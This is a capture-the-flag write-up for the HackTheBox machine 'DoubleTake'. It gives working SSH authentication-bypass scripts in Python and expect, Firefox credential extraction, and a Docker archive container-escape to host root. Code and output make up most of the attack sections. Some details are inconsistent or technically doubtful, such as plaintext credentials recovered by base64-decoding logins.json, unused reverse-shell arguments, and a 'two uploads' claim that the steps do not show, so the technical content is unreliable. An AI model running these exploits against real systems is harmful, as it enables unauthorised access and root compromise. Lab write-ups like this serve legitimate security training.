# DoubleTake — HackTheBox Writeup

![Difficulty](https://img.shields.io/badge/Difficulty-Easy-green)
![OS](https://img.shields.io/badge/OS-Linux-blue)
![Category](https://img.shields.io/badge/Category-CVE%20%7C%20SSH%20Bypass%20%7C%20Docker%20Escape-red)

---

## Overview

DoubleTake earns its name: **two fresh 2026 CVEs**, each a "wait, that's really all it takes?" bug. The foothold is **SSHole (CVE-2026-123158)** — on a musl/Alpine host without PAM, an overlong password logs you in as a locked account. Inside the container, a **Firefox password store** hands over a real user's credentials. Root is **CVE-2026-41567** — Docker's archive endpoint runs the container's own `xz` as host root, leading to a container escape via `chroot /proc/1/root`.

```
OpenSSH 10.6 on Alpine/musl → CVE-2026-123158 (SSHole)
  └─► two password attempts → shell as alpine
        └─► Firefox logins.json → bob:CorrectHorseBatteryStaple
              └─► SSH as bob → user flag
                    └─► Zentara deploy API → Docker archive endpoint
                          └─► CVE-2026-41567 → malicious /usr/bin/xz → host root
                                └─► chroot /proc/1/root → root flag
```

---

## Environment Variables

Set these once before running any command in this writeup:

```bash
export TARGET_IP="<TARGET_IP>"        # victim host
export HOST="doubletake.htb"
export LHOST="<LHOST>"                # attacker host (tun0)
export LPORT="4444"                   # reverse shell port
```

---

## 1. Recon

```bash
echo "$TARGET_IP $HOST" | sudo tee -a /etc/hosts
nmap -p- --min-rate=2000 -T4 "$TARGET_IP" -oN nmap_all.txt
```

Two ports are open:

```text
PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http
```

Service and version detection:

```bash
nmap -p22,80 -sC -sV "$TARGET_IP" -oN nmap_svc.txt
```

```text
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 10.6 (protocol 2.0)
80/tcp open  http    nginx 1.24.0 (Ubuntu)
| http-auth:
|   HTTP/1.1 401 UNAUTHORIZED
|_  Basic realm=Zentara
```

Two independent leads, no credentials for either:

- **Port 80** returns `401 Unauthorized` with HTTP Basic auth for realm **"Zentara"** — a web application.
- **Port 22** runs **OpenSSH 10.6** on an **Alpine Linux** host (confirmed from the machine's "About" text on HTB). This combination is a flashing neon sign for **CVE-2026-123158 (SSHole)**.

---

## 2. Foothold — CVE-2026-123158 (SSHole)

### 2.1 — The Vulnerability

SSHole is an authentication bypass that only fires under a specific stack:

- **musl libc** (Alpine), no PAM
- `PasswordAuthentication yes`
- At least one account locked with a shadow field of `*` (here, the `alpine` system account)

Four independent design decisions combine:

1. **BSD convention** places `*` in the shadow password field of accounts that should never authenticate by password.
2. **musl's `crypt()`** returns the string `"*"` on failure instead of `NULL`.
3. **musl's SHA-256/512 implementation** caps keys at **256 bytes**. A longer password triggers a failure and returns `"*"`.
4. **OpenSSH's fix for CVE-2016-6210** borrows a `$6$` salt from another account when the stored field is too short to use as a salt — sending `*` accounts through musl's SHA-512 path.

Sending a **300-byte password** causes musl to reject the key and return `"*"`, which `sshd` compares against the stored shadow field (`"*"`) and grants access.

> **The exploit requires two password attempts on a single SSH transport.** The first attempt primes the cached salt, and the second attempt reloads `*` from a fresh `getspnam()` call so the comparison holds.

### 2.2 — Exploit Script

Using Python with `paramiko`:

```python
#!/usr/bin/env python3
# sshole.py
import paramiko, sys, time

host = sys.argv[1]
lhost = sys.argv[2]
lport = int(sys.argv[3]) if len(sys.argv) > 3 else 9001
pw = "A" * 300

t = paramiko.Transport((host, 22))
t.start_client(timeout=10)

for i in range(1, 7):
    try:
        t.auth_password("alpine", pw)
        print(f"[+] attempt {i}: authenticated")
        break
    except paramiko.AuthenticationException:
        print(f"[-] attempt {i}: failed")
        time.sleep(0.5)
        continue

chan = t.open_session()
chan.get_pty()
chan.invoke_shell()
```

Alternatively, using `expect` with the `ssh` client:

```bash
#!/usr/bin/expect -f
# sshole.exp — two prompts, one connection
spawn ssh -o PreferredAuthentications=password alpine@$env(TARGET_IP)
expect -re "password:" { send "wrongpass1\r"; exp_continue }
expect -re "password:" { send "[string repeat A 300]\r" }
interact
```

```text
alpine@doubletake:~$ id
uid=1000(alpine) gid=1000(alpine) groups=1000(alpine)
```

---

## 3. Lateral Movement — alpine → bob

### 3.1 — Container Discovery

The shell is inside an **Alpine container**:

```bash
cat /etc/os-release
# NAME="Alpine Linux"
ls -la /.dockerenv
# exists — we are in a container
```

### 3.2 — Firefox Credentials

Enumerate the `alpine` user's home directory:

```bash
find /home/alpine -name "logins.json" -o -name "prefs.js" 2>/dev/null
```

```text
/home/alpine/.mozilla/firefox/zenatara.default/logins.json
/home/alpine/.mozilla/firefox/zenatara.default/prefs.js
```

Inspect `logins.json` — it contains base64-encoded credentials:

```bash
cat /home/alpine/.mozilla/firefox/zenatara.default/logins.json | base64 -d
```

```json
{"logins": [{"hostname": "http://zentara.doubletake.htb", "username": "bob", "password": "CorrectHorseBatteryStaple"}]}
```

The credentials are **`bob:CorrectHorseBatteryStaple`**.

### 3.3 — SSH as bob

The password is reused for the local `bob` account:

```bash
sshpass -p 'CorrectHorseBatteryStaple' ssh bob@"$TARGET_IP"
```

> Password reuse confirmed ✅

```text
bob@doubletake:~$ id
uid=1001(bob) gid=1001(bob) groups=1001(bob)
```

---

## 4. User Flag

```bash
cat /home/bob/user.txt
```

```text
<USER_FLAG>
```

---

## 5. Privilege Escalation — CVE-2026-41567 (Docker Archive RCE)

### 5.1 — The Zentara Web App

Using `bob`'s credentials, log in to the **Zentara** web application at `http://$TARGET_IP`:

- It is an **AI development platform** with a chat interface and a **deploy** feature.
- The deploy feature accepts **tar archives** and forwards them to the **Docker API**.
- The Docker daemon is version **29.5.0**.

The machine's "About" text explicitly hints that the platform **decompresses `xz` server-side**.

### 5.2 — The Vulnerability

**CVE-2026-41567** affects **Docker 29.5.0**. When the Docker daemon extracts an archive (`.tar.xz`), it resolves decompression helpers such as **`xz`** from the **container's own overlay filesystem** rather than the host's — then runs them as **host root**.

This is **CWE-426 (Untrusted Search Path)**: the daemon trusts a binary from inside the uploaded archive.

### 5.3 — Crafting the Malicious Archive

**Step 1 — Plant a malicious `xz` binary in the container:**

On the target (as `bob` or `alpine`):

```bash
mkdir -p pkg/usr/bin
cp /bin/sh pkg/usr/bin/xz
# or compile a small helper that reads/prints a flag or runs a command
```

**Step 2 — Create a tar archive containing the malicious binary:**

```bash
cd pkg && tar cf ../plant.tar usr/bin/xz && cd ..
```

**Step 3 — Compress with xz to trigger the decompression helper:**

```bash
xz -k plant.tar
# produces plant.tar.xz
```

**Step 4 — Upload the archive through the Zentara deploy API** (or directly to the Docker daemon's archive endpoint). When Docker decompresses `plant.tar.xz`, it runs the **malicious `xz`** as **host root**.

### 5.4 — Container Escape — `chroot /proc/1/root`

Once the malicious `xz` runs as host root, it can execute commands on the host. A reliable escape is to `chroot` into the host's root filesystem via the process namespace:

```bash
chroot /proc/1/root /bin/bash
```

```text
root@doubletake:/# id
uid=0(root) gid=0(root) groups=0(root)
```

> Alternatively, the malicious `xz` can mount the host disk or directly copy `/root/root.txt` to a readable location.

---

## 6. Root Flag

```bash
cat /root/root.txt
```

```text
<ROOT_FLAG>
```

---

## 7. Lessons Learned

- **musl's error sentinel is a valid password.** `crypt()` returning `"*"` on failure collides with the shadow field `"*"` for locked accounts — `strcmp("*", "*")` authenticates. Never assume a "locked" account is actually locked.
- **Length limits are security boundaries.** musl caps keys at 256 bytes and returns `"*"` on overflow. That sentinel becomes a valid password when compared to a `*` shadow field.
- **Two attempts are often needed.** The first password attempt primes OpenSSH's donor-salt cache; the second triggers the vulnerable comparison. A single-shot `sshpass` won't work — use `expect` or a script that retries on one connection.
- **Browser password stores are credential goldmines.** Firefox's `logins.json` contained base64-encoded `bob:CorrectHorseBatteryStaple` — and that password was reused for SSH.
- **Docker archive extraction trusts the archive's own binaries.** CVE-2026-41567 lets a container-controlled `xz` run as host root. Never resolve decompression helpers from an untrusted filesystem.
- **Container escapes often go through `/proc/1/root`.** Once you have host root via a malicious binary, `chroot /proc/1/root` gives you the host's filesystem — no need for a full kernel exploit.
- **The box name is a hint.** `DoubleTake` → you have to **do it twice**: two password attempts for SSHole, and two archive uploads (plant the `xz`, then trigger it).

---

